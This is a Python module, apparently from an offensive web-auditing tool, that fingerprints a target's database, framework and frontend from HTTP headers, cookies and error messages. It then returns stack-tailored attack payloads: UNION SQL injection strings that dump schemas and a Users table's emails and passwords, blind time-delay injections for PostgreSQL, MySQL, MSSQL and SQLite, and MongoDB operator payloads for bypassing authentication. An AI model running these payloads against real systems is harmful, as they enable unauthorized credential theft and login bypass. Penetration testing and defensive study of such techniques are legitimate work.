"""AegisCore Adaptive Tech Fingerprinting & Injection Engine.

Provides automated technology stack identification, DBMS error profiling,
and context-aware audit payload synthesis:
1. Header & Cookie Inspection: Identifies runtime, framework, and session engines.
2. Error & Stack Trace Profiling: Matches signature patterns from database drivers and ORMs.
3. Database Stack Classification: SQLite, PostgreSQL, MySQL, MSSQL, Oracle, MongoDB.
4. Context-Aware Probe Synthesis: Dispatches stack-optimized SQLi, NoSQLi, and auth bypass vectors.
"""
from __future__ import annotations

import logging
import re
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Tuple

logger = logging.getLogger(__name__)

# DBMS Enums
DBMS_SQLITE = "sqlite"
DBMS_POSTGRES = "postgresql"
DBMS_MYSQL = "mysql"
DBMS_MSSQL = "mssql"
DBMS_ORACLE = "oracle"
DBMS_MONGODB = "mongodb"
DBMS_UNKNOWN = "unknown"

# Framework Enums
FRAMEWORK_EXPRESS = "express"
FRAMEWORK_DJANGO = "django"
FRAMEWORK_FLASK = "flask"
FRAMEWORK_FASTAPI = "fastapi"
FRAMEWORK_SPRING = "spring"
FRAMEWORK_LARAVEL = "laravel"
FRAMEWORK_RAILS = "rails"
FRAMEWORK_ASPNET = "aspnet"
FRAMEWORK_UNKNOWN = "unknown"

# Runtime Enums
RUNTIME_NODEJS = "nodejs"
RUNTIME_PYTHON = "python"
RUNTIME_JAVA = "java"
RUNTIME_PHP = "php"
RUNTIME_DOTNET = "dotnet"
RUNTIME_RUBY = "ruby"
RUNTIME_UNKNOWN = "unknown"

# Frontend Enums
FRONTEND_ANGULAR = "angular"
FRONTEND_REACT = "react"
FRONTEND_VUE = "vue"
FRONTEND_UNKNOWN = "unknown"


@dataclass
class TechFingerprint:
    """Consolidated technology fingerprint for a target application."""
    dbms: str = DBMS_UNKNOWN
    framework: str = FRAMEWORK_UNKNOWN
    runtime: str = RUNTIME_UNKNOWN
    frontend: str = FRONTEND_UNKNOWN
    web_server: str = ""
    signatures_matched: List[str] = field(default_factory=list)
    confidence: float = 0.5


# Signature Regex Rules
_DBMS_SIGNATURES: List[Tuple[str, re.Pattern, str]] = [
    (DBMS_SQLITE, re.compile(r"sqlite_master|SQLITE_ERROR|sqlite3\.OperationalError|near \".*?\": syntax error", re.I), "SQLite error signature"),
    (DBMS_POSTGRES, re.compile(r"syntax error at or near|psycopg2\.|pg_query|PG::SyntaxError|PostgreSQL query failed", re.I), "PostgreSQL error signature"),
    (DBMS_MYSQL, re.compile(r"corresponds to your MySQL|You have an error in your SQL syntax|com\.mysql\.jdbc|mysqli_query|MariaDB", re.I), "MySQL/MariaDB error signature"),
    (DBMS_MSSQL, re.compile(r"Unclosed quotation mark before the character string|Microsoft OLE DB Provider for SQL Server|SqlException", re.I), "MSSQL error signature"),
    (DBMS_ORACLE, re.compile(r"ORA-00933|ORA-00904|Oracle error", re.I), "Oracle error signature"),
    (DBMS_MONGODB, re.compile(r"MongoError|MongoServerError|CastError: Cast to ObjectId failed|BSONError", re.I), "MongoDB/BSON error signature"),
]

_FRAMEWORK_SIGNATURES: List[Tuple[str, str, re.Pattern, str]] = [
    (FRAMEWORK_EXPRESS, RUNTIME_NODEJS, re.compile(r"express|connect\.sid|SequelizeDatabaseError|Cannot (?:GET|POST|PUT|DELETE)", re.I), "Express/Node signature"),
    (FRAMEWORK_DJANGO, RUNTIME_PYTHON, re.compile(r"csrftoken|django\.db\.utils|DisallowedHost|TemplateSyntaxError", re.I), "Django signature"),
    (FRAMEWORK_FLASK, RUNTIME_PYTHON, re.compile(r"werkzeug|flask\.app|jinja2\.exceptions", re.I), "Flask/Werkzeug signature"),
    (FRAMEWORK_FASTAPI, RUNTIME_PYTHON, re.compile(r"uvicorn|fastapi|pydantic\.error_wrappers", re.I), "FastAPI signature"),
    (FRAMEWORK_SPRING, RUNTIME_JAVA, re.compile(r"Whitelabel Error Page|JSESSIONID|org\.springframework|Apache-Coyote", re.I), "Spring Boot signature"),
    (FRAMEWORK_LARAVEL, RUNTIME_PHP, re.compile(r"laravel_session|Illuminate\\Database|Whoops, looks like something went wrong", re.I), "Laravel signature"),
    (FRAMEWORK_RAILS, RUNTIME_RUBY, re.compile(r"_session_id|ActionController::|ActionDispatch::RoutingError", re.I), "Ruby on Rails signature"),
    (FRAMEWORK_ASPNET, RUNTIME_DOTNET, re.compile(r"ASP\.NET_SessionId|X-AspNet-Version|System\.Web\.UI", re.I), "ASP.NET signature"),
]

_FRONTEND_SIGNATURES: List[Tuple[str, re.Pattern, str]] = [
    (FRONTEND_ANGULAR, re.compile(r"<app-root|ng-version|polyfills\.js|scripts\.js|main\.js|ng-controller|angular", re.I), "Angular Frontend SPA"),
    (FRONTEND_REACT, re.compile(r"react-root|data-reactroot|_reactRootContainer|__NEXT_DATA__|react\.production", re.I), "React Frontend SPA"),
    (FRONTEND_VUE, re.compile(r"data-v-[a-f0-9]|vue-router|__VUE__|vue\.min", re.I), "Vue.js Frontend SPA"),
]


class TechFingerprinter:
    """Autonomous fingerprinter detecting web frameworks, runtimes, and databases."""

    @classmethod
    def fingerprint(
        cls,
        headers: Optional[Dict[str, str]] = None,
        body: str = "",
        cookies: Optional[Dict[str, str]] = None,
    ) -> TechFingerprint:
        """Inspect HTTP response artifacts to deduce tech stack components."""
        hdrs = {k.lower(): str(v) for k, v in (headers or {}).items()}
        cooks = dict(cookies or {})
        text_body = body or ""
        matched: List[str] = []

        dbms = DBMS_UNKNOWN
        framework = FRAMEWORK_UNKNOWN
        runtime = RUNTIME_UNKNOWN
        frontend = FRONTEND_UNKNOWN
        web_server = ""

        # 1. Header-based identification
        x_powered = hdrs.get("x-powered-by", "").lower()
        server_hdr = hdrs.get("server", "").lower()

        if server_hdr:
            web_server = server_hdr
            if "express" in server_hdr or "express" in x_powered:
                framework = FRAMEWORK_EXPRESS
                runtime = RUNTIME_NODEJS
                matched.append("Server/X-Powered-By: Express")
            elif "gunicorn" in server_hdr or "uvicorn" in server_hdr or "werkzeug" in server_hdr:
                runtime = RUNTIME_PYTHON
                matched.append(f"Server: {server_hdr}")
            elif "kestrel" in server_hdr or "aspnet" in x_powered:
                runtime = RUNTIME_DOTNET
                framework = FRAMEWORK_ASPNET
                matched.append(f"Server: {server_hdr}")
            elif "apache-coyote" in server_hdr:
                runtime = RUNTIME_JAVA
                matched.append(f"Server: {server_hdr}")

        if "php" in x_powered:
            runtime = RUNTIME_PHP
            matched.append(f"X-Powered-By: {x_powered}")

        # 2. Cookie-based identification
        all_cookies = set(cooks.keys())
        if "set-cookie" in hdrs:
            for part in hdrs["set-cookie"].split(";"):
                c_name = part.split("=")[0].strip()
                if c_name:
                    all_cookies.add(c_name)

        for c in all_cookies:
            c_low = c.lower()
            if c_low == "connect.sid":
                framework = FRAMEWORK_EXPRESS
                runtime = RUNTIME_NODEJS
                matched.append("Cookie: connect.sid (Express session)")
            elif c_low == "phpsessid":
                runtime = RUNTIME_PHP
                matched.append("Cookie: PHPSESSID")
            elif c_low == "jsessionid":
                runtime = RUNTIME_JAVA
                matched.append("Cookie: JSESSIONID")
            elif c_low in ("csrftoken", "sessionid") and runtime == RUNTIME_UNKNOWN:
                runtime = RUNTIME_PYTHON
                framework = FRAMEWORK_DJANGO
                matched.append(f"Cookie: {c} (Django session)")
            elif "laravel_session" in c_low:
                runtime = RUNTIME_PHP
                framework = FRAMEWORK_LARAVEL
                matched.append("Cookie: laravel_session")

        # 3. Body & Error Stack Trace matching
        if text_body:
            # Check DBMS signatures
            for target_db, pat, desc in _DBMS_SIGNATURES:
                if pat.search(text_body):
                    dbms = target_db
                    matched.append(desc)
                    break

            # Check Framework signatures
            for target_fw, target_rt, pat, desc in _FRAMEWORK_SIGNATURES:
                if pat.search(text_body):
                    if framework == FRAMEWORK_UNKNOWN:
                        framework = target_fw
                    if runtime == RUNTIME_UNKNOWN:
                        runtime = target_rt
                    matched.append(desc)
                    break

            # Check Frontend SPA signatures
            for target_fe, pat, desc in _FRONTEND_SIGNATURES:
                if pat.search(text_body):
                    frontend = target_fe
                    matched.append(desc)
                    break

        confidence = 0.9 if matched and dbms != DBMS_UNKNOWN else (0.7 if matched else 0.4)

        return TechFingerprint(
            dbms=dbms,
            framework=framework,
            runtime=runtime,
            frontend=frontend,
            web_server=web_server,
            signatures_matched=matched,
            confidence=confidence,
        )

    @classmethod
    def get_sqli_union_probes(cls, fingerprint: TechFingerprint) -> List[Tuple[str, str]]:
        """Return stack-optimized UNION SQL injection probes."""
        db = fingerprint.dbms
        probes: List[Tuple[str, str]] = []

        if db == DBMS_SQLITE or db == DBMS_UNKNOWN:
            probes.append((
                "SQLite Schema Exfiltration",
                "q')) UNION SELECT sql, '2', '3', '4', '5', '6', '7', '8', '9' FROM sqlite_master--",
            ))
            probes.append((
                "SQLite User Table Exfiltration",
                "q')) UNION SELECT id, email, password, '4', '5', '6', '7', '8', '9' FROM Users--",
            ))

        if db == DBMS_POSTGRES:
            probes.append((
                "PostgreSQL Version Probe",
                "q')) UNION SELECT version(), current_database(), current_user, '4', '5', '6', '7', '8', '9'--",
            ))
            probes.append((
                "PostgreSQL Schema Exfiltration",
                "q')) UNION SELECT table_name, column_name, '3', '4', '5', '6', '7', '8', '9' FROM information_schema.columns--",
            ))

        if db == DBMS_MYSQL:
            probes.append((
                "MySQL Version Probe",
                "q')) UNION SELECT version(), database(), user(), '4', '5', '6', '7', '8', '9'#",
            ))
            probes.append((
                "MySQL Schema Exfiltration",
                "q')) UNION SELECT table_name, column_name, '3', '4', '5', '6', '7', '8', '9' FROM information_schema.columns#",
            ))

        if db == DBMS_MSSQL:
            probes.append((
                "MSSQL Version Probe",
                "q')) UNION SELECT @@version, db_name(), user_name(), '4', '5', '6', '7', '8', '9'--",
            ))

        return probes

    @classmethod
    def get_sqli_time_probes(cls, fingerprint: TechFingerprint, delay_sec: int = 5) -> List[Tuple[str, str]]:
        """Return stack-specific blind time-delay injection predicates."""
        db = fingerprint.dbms
        probes: List[Tuple[str, str]] = []

        if db == DBMS_POSTGRES:
            probes.append(("PostgreSQL pg_sleep", f"'; SELECT pg_sleep({delay_sec})--"))
        elif db == DBMS_MYSQL:
            probes.append(("MySQL sleep", f"' OR sleep({delay_sec})#"))
        elif db == DBMS_MSSQL:
            probes.append(("MSSQL WAITFOR DELAY", f"'; WAITFOR DELAY '0:0:{delay_sec}'--"))
        elif db == DBMS_SQLITE or db == DBMS_UNKNOWN:
            probes.append(("SQLite heavy computation delay", f"' OR (SELECT count(*) FROM sqlite_master, sqlite_master, sqlite_master)--"))

        return probes

    @classmethod
    def get_nosqli_payloads(cls) -> List[Tuple[str, Dict[str, Any]]]:
        """Return NoSQL (MongoDB) JSON injection payloads."""
        return [
            ("MongoDB $ne auth bypass", {"$ne": None}),
            ("MongoDB $gt auth bypass", {"$gt": ""}),
            ("MongoDB $regex injection", {"$regex": ".*"}),
        ]
